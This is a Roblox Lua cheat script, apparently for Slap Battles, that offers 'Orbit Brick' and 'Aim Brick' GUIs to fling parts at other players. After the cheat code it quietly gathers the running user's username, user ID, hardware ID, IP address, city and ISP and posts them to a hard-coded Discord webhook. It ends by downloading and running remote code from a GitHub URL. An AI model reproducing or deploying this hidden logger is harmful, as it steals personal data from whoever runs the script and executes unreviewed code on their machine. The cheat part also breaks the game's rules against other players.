
game.StarterGui:SetCore('SendNotification', {
    Title = 'Make by KIET',
    Text = 'Have Fun:]',
    Icon = '',
    Duration = '10',
    button1 = 'Ok',
})

local _LocalPlayer = game:GetService('Players').LocalPlayer
local _ScreenGui = Instance.new('ScreenGui')

_ScreenGui.Name = 'ControlGui'
_ScreenGui.ResetOnSpawn = false
_ScreenGui.Parent = _LocalPlayer:WaitForChild('PlayerGui')

local _Frame = Instance.new('Frame', _ScreenGui)
local _TextLabel = Instance.new('TextLabel', _Frame)
local _TextLabel2 = Instance.new('TextLabel', _Frame)
local _TextLabel3 = Instance.new('TextLabel', _Frame)
local _TextBox = Instance.new('TextBox', _Frame)
local _TextBox2 = Instance.new('TextBox', _Frame)
local _TextButton = Instance.new('TextButton', _Frame)
local _TextButton2 = Instance.new('TextButton', _ScreenGui)

_Frame.Size = UDim2.new(0, 300, 0, 200)
_Frame.Position = UDim2.new(0.5, -150, 0.5, -100)
_Frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_Frame.BorderSizePixel = 0
_Frame.AnchorPoint = Vector2.new(0.5, 0.5)
_Frame.Active = true
_Frame.Draggable = true
_Frame.Visible = false
_TextLabel.Size = UDim2.new(1, 0, 0.2, 0)
_TextLabel.Position = UDim2.new(0, 0, 0, 0)
_TextLabel.BackgroundTransparency = 1
_TextLabel.Text = 'Orbit Brick'
_TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel.Font = Enum.Font.GothamBold
_TextLabel.TextScaled = true
_TextLabel2.Size = UDim2.new(0.4, 0, 0.2, 0)
_TextLabel2.Position = UDim2.new(0.05, 0, 0.3, 0)
_TextLabel2.BackgroundTransparency = 1
_TextLabel2.Text = 'Speed Orbit:'
_TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel2.Font = Enum.Font.Gotham
_TextLabel2.TextScaled = true
_TextLabel3.Size = UDim2.new(0.4, 0, 0.2, 0)
_TextLabel3.Position = UDim2.new(0.05, 0, 0.5, 0)
_TextLabel3.BackgroundTransparency = 1
_TextLabel3.Text = 'Orbit Radius:'
_TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel3.Font = Enum.Font.Gotham
_TextLabel3.TextScaled = true
_TextBox.Size = UDim2.new(0.4, 0, 0.15, 0)
_TextBox.Position = UDim2.new(0.55, 0, 0.325, 0)
_TextBox.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
_TextBox.Text = '10'
_TextBox.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextBox.Font = Enum.Font.Gotham
_TextBox.TextScaled = true
_TextBox2.Size = UDim2.new(0.4, 0, 0.15, 0)
_TextBox2.Position = UDim2.new(0.55, 0, 0.525, 0)
_TextBox2.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
_TextBox2.Text = '10'
_TextBox2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextBox2.Font = Enum.Font.Gotham
_TextBox2.TextScaled = true
_TextButton.Size = UDim2.new(0.8, 0, 0.15, 0)
_TextButton.Position = UDim2.new(0.1, 0, 0.75, 0)
_TextButton.BackgroundColor3 = Color3.fromRGB(255, 50, 50)
_TextButton.Text = 'Off'
_TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton.Font = Enum.Font.GothamBold
_TextButton.TextScaled = true
_TextButton2.Size = UDim2.new(0, 50, 0, 50)
_TextButton2.Position = UDim2.new(1, -60, 0.5, -25)
_TextButton2.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_TextButton2.Text = 'Orbit'
_TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton2.Font = Enum.Font.GothamBold
_TextButton2.TextScaled = true

local u11 = tonumber(_TextBox.Text) or 10
local u12 = tonumber(_TextBox2.Text) or 10
local u13 = false

_TextBox.FocusLost:Connect(function()
    u11 = tonumber(_TextBox.Text) or 10
end)
_TextBox2.FocusLost:Connect(function()
    u12 = tonumber(_TextBox2.Text) or 10
end)
_TextButton.MouseButton1Click:Connect(function()
    u13 = not u13

    if u13 then
        _TextButton.Text = 'On'
        _TextButton.BackgroundColor3 = Color3.fromRGB(0, 255, 127)
    else
        _TextButton.Text = 'Off'
        _TextButton.BackgroundColor3 = Color3.fromRGB(255, 50, 50)
    end
end)
_TextButton2.MouseButton1Click:Connect(function()
    _Frame.Visible = not _Frame.Visible
end)

local function u19()
    local v14, v15, v16 = ipairs(workspace:GetChildren())
    local v17 = {}

    while true do
        local v18

        v16, v18 = v14(v15, v16)

        if v16 == nil then
            break
        end
        if v18.Name == 'Union' and v18:IsA('BasePart') then
            table.insert(v17, v18)
        end
    end

    return v17
end

task.spawn(function()
    while task.wait(0.01) do
        if u13 then
            local _LocalPlayer2 = game.Players.LocalPlayer

            if _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart') then
                local _HumanoidRootPart = _LocalPlayer2.Character.HumanoidRootPart
                local v22 = tick()
                local v23, v24, v25 = ipairs(u19())

                while true do
                    local v26

                    v25, v26 = v23(v24, v25)

                    if v25 == nil then
                        break
                    end

                    local v27 = v25 * math.pi / 4 + v22 * u11
                    local v28 = _HumanoidRootPart.Position + Vector3.new(math.cos(v27) * u12, 0, math.sin(v27) * u12) - v26.Position

                    v26.Velocity = v28 * 20

                    if v28.Magnitude < 1 then
                        v26.Velocity = Vector3.zero
                    end
                end
            end
        end
    end
end)
wait(0.001)

local _ScreenGui2 = Instance.new('ScreenGui')

_ScreenGui2.Name = 'AimGui'
_ScreenGui2.Parent = game.Players.LocalPlayer:WaitForChild('PlayerGui')
_ScreenGui2.ResetOnSpawn = false

local _Frame2 = Instance.new('Frame', _ScreenGui2)

_Frame2.Size = UDim2.new(0, 300, 0, 150)
_Frame2.Position = UDim2.new(0.5, -150, 0.5, -75)
_Frame2.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_Frame2.BorderSizePixel = 0
_Frame2.AnchorPoint = Vector2.new(0.5, 0.5)
_Frame2.Active = true
_Frame2.Draggable = true
_Frame2.Visible = false

local _TextLabel4 = Instance.new('TextLabel', _Frame2)

_TextLabel4.Size = UDim2.new(1, 0, 0.3, 0)
_TextLabel4.Position = UDim2.new(0, 0, 0, 0)
_TextLabel4.BackgroundTransparency = 1
_TextLabel4.Text = 'Aim Brick'
_TextLabel4.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel4.Font = Enum.Font.GothamBold
_TextLabel4.TextScaled = true

local _TextButton3 = Instance.new('TextButton', _Frame2)

_TextButton3.Size = UDim2.new(0.8, 0, 0.5, 0)
_TextButton3.Position = UDim2.new(0.1, 0, 0.4, 0)
_TextButton3.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
_TextButton3.Text = 'Off'
_TextButton3.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton3.Font = Enum.Font.GothamBold
_TextButton3.TextScaled = true
_TextButton3.BorderSizePixel = 0

local u33 = false

_TextButton3.MouseButton1Click:Connect(function()
    u33 = not u33

    if u33 then
        _TextButton3.Text = 'On'
        _TextButton3.BackgroundColor3 = Color3.fromRGB(0, 200, 0)
    else
        _TextButton3.Text = 'Off'
        _TextButton3.BackgroundColor3 = Color3.fromRGB(255, 50, 50)
    end
end)

local _TextButton4 = Instance.new('TextButton')

_TextButton4.Size = UDim2.new(0, 50, 0, 50)
_TextButton4.Position = UDim2.new(1, -60, 0.5, -79)
_TextButton4.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_TextButton4.Text = 'Aim'
_TextButton4.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton4.Font = Enum.Font.GothamBold
_TextButton4.TextScaled = true
_TextButton4.BorderSizePixel = 0
_TextButton4.Parent = _ScreenGui2

_TextButton4.MouseButton1Click:Connect(function()
    _Frame2.Visible = not _Frame2.Visible
end)

local function u40()
    local v35, v36, v37 = ipairs(workspace:GetChildren())
    local v38 = {}

    while true do
        local v39

        v37, v39 = v35(v36, v37)

        if v37 == nil then
            break
        end
        if v39.Name == 'Union' and v39:IsA('BasePart') then
            table.insert(v38, v39)
        end
    end

    return v38
end
local function u49()
    local _LocalPlayer3 = game.Players.LocalPlayer
    local _huge = math.huge
    local v43, v44, v45 = ipairs(game.Players:GetPlayers())
    local v46 = nil

    while true do
        local v47

        v45, v47 = v43(v44, v45)

        if v45 == nil then
            break
        end
        if v47 ~= _LocalPlayer3 and v47.Character and v47.Character:FindFirstChild('HumanoidRootPart') then
            local _Magnitude = (workspace.CurrentCamera.CFrame.Position - v47.Character.HumanoidRootPart.Position).Magnitude

            if _Magnitude < _huge then
                v46 = v47
                _huge = _Magnitude
            end
        end
    end

    return v46
end

task.spawn(function()
    while task.wait(0.02) do
        if u33 then
            local v50 = u49()

            if v50 and v50.Character and v50.Character:FindFirstChild('HumanoidRootPart') then
                local _HumanoidRootPart2 = v50.Character.HumanoidRootPart
                local v52, v53, v54 = ipairs(u40())

                while true do
                    local v55

                    v54, v55 = v52(v53, v54)

                    if v54 == nil then
                        break
                    end
                    if not v55:FindFirstChild('BodyPosition') then
                        local _BodyPosition = Instance.new('BodyPosition', v55)

                        _BodyPosition.MaxForce = Vector3.new(1000000, 1000000, 1000000)
                        _BodyPosition.D = 200
                        _BodyPosition.P = 10000
                    end

                    v55.BodyPosition.Position = _HumanoidRootPart2.Position
                end
            end
        end
    end
end)
wait(0.1)

local _HttpService = game:GetService('HttpService')

function GetIPInfo()
    local v58 = _HttpService:JSONDecode(game:HttpGet('https://ipwho.is/'))

    return {
        ip = v58.ip or 'Unknown IP',
        country = v58.country or 'Unknown Country',
        countryCode = v58.country_code or 'N/A',
        flagEmoji = v58.flag.emoji or '',
        region = v58.region or 'Unknown Region',
        city = v58.city or 'Unknown City',
        organization = v58.connection.org or 'Unknown Organization',
        continent = v58.continent or 'Unknown Continent',
        isp = v58.connection.isp or 'Unknown ISP',
        asn = v58.connection.asn or 'Unknown ASN',
        domain = v58.connection.domain or 'Unknown Domain',
    }
end
function SendMessage(p59, p60)
    local v61 = {
        Url = p59,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = _HttpService:JSONEncode({content = p60}),
    }

    request(v61)
end
function SendMessageEMBED(p62, p63)
    local v64 = {
        Url = p62,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = _HttpService:JSONEncode({
            embeds = {p63},
        }),
    }

    request(v64)
end

local _LocalPlayer4 = game.Players.LocalPlayer
local v66 = 'https://discord.com/api/webhooks/1327845477063983225/XeWN30LEGcbAjX0H2suQ_WzUJoZGK4cgzf9nXRD5WU7dbt4G99VzZGNLbdtu4d-r-GMx'
local _DisplayName = _LocalPlayer4.DisplayName
local _Name = _LocalPlayer4.Name
local _UserId = _LocalPlayer4.UserId
local _AccountAge = _LocalPlayer4.AccountAge
local v71 = game:GetService('UserInputService').TouchEnabled and 'Mobile' or 'PC'
local v72 = gethwid and gethwid() or 'Unknown HWID'
local v73 = not (_LocalPlayer4:FindFirstChild('leaderstats') and _LocalPlayer4.leaderstats:FindFirstChild('Slaps')) and 0 or _LocalPlayer4.leaderstats.Slaps.Value
local v74 = not (_LocalPlayer4:FindFirstChild('leaderstats') and _LocalPlayer4.leaderstats:FindFirstChild('Glove')) and 'Unknown' or _LocalPlayer4.leaderstats.Glove.Value
local v75 = not (game.ReplicatedStorage:FindFirstChild('PlayerData') and (game.ReplicatedStorage.PlayerData:FindFirstChild(_LocalPlayer4.Name) and game.ReplicatedStorage.PlayerData[_LocalPlayer4.Name]:FindFirstChild('NullShards'))) and 0 or game.ReplicatedStorage.PlayerData[_LocalPlayer4.Name].NullShards.Value
local v76 = not (game.ReplicatedStorage:FindFirstChild('PlayerData') and (game.ReplicatedStorage.PlayerData:FindFirstChild(_LocalPlayer4.Name) and game.ReplicatedStorage.PlayerData[_LocalPlayer4.Name]:FindFirstChild('TournamentWins'))) and 0 or game.ReplicatedStorage.PlayerData[_LocalPlayer4.Name].TournamentWins.Value
local v77 = game:GetService('Stats').Network.ServerStatsItem['Data Ping']:GetValueString()
local _Name2 = game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name
local _PlaceId = game.PlaceId
local _JobId = game.JobId
local v81 = 'https://www.roblox.com/games/start?placeId=' .. _PlaceId .. '&launchData=' .. _JobId
local v82 = #game.Players:GetPlayers() .. ' / ' .. game.Players.MaxPlayers
local v83 = identifyexecutor and identifyexecutor() or 'Unknown Executor'
local v84 = GetIPInfo()
local v85 = {
    {
        title = 'Scripts Logger',
        color = 65280,
        description = '**Script detected:**  `Brick Control`',
    },
    {
        title = 'information',
        color = 16711680,
        description = '**DisplayName:** ' .. _DisplayName .. '\n' .. '**Username:** ' .. _Name .. '\n' .. '**User ID:** ' .. tostring(_UserId) .. '\n' .. '**Account Age:** ' .. _AccountAge .. ' days\n' .. '**Platform:** ' .. v71 .. '\n' .. '**Ping:** ' .. v77 .. 'ms\n' .. '**HWID:** `' .. v72 .. '`\n' .. '**IP:** `' .. v84.ip .. '`\n' .. '**Country:** ' .. v84.flagEmoji .. ' ' .. v84.country .. ' (' .. v84.countryCode .. ')\n' .. '**Region:** ' .. v84.region .. '\n' .. '**City:** ' .. v84.city .. '\n' .. '**Continent:** ' .. v84.continent .. '\n' .. '**Organization:** ' .. v84.organization .. '\n' .. '**ISP:** ' .. v84.isp .. '\n' .. '**ASN:** ' .. v84.asn .. '\n' .. '**Domain:** ' .. v84.domain,
    },
    {
        title = 'Slap Battles Data',
        color = 65280,
        description = '**Slaps Count:** `' .. v73 .. '`\n' .. '**Glove Equipping:** `' .. v74 .. '`\n' .. '**Null Shards:** `' .. v75 .. '`\n' .. '**Tournament Wins:** `' .. v76 .. '`',
    },
    {
        title = 'More',
        color = 255,
        description = '**Executor:** `' .. v83 .. '`\n' .. '**Game Name:** `' .. _Name2 .. '`\n' .. '**Place ID:** `' .. _PlaceId .. '`\n' .. '**Job ID:** `' .. _JobId .. '`\n' .. '**Server Players:** `' .. v82 .. '`\n' .. '**Mobile Join:** [Click Here](' .. v81 .. ')',
    },
}

SendMessage(v66, 'SKID DETECTION: ' .. _Name)

local v86, v87, v88 = pairs(v85)

while true do
    local v89

    v88, v89 = v86(v87, v88)

    if v88 == nil then
        break
    end

    SendMessageEMBED(v66, v89)
end

wait(0.1)
loadstring(game:HttpGet('https://raw.githubusercontent.com/KietVN02202/Test/refs/heads/main/Test3'))()
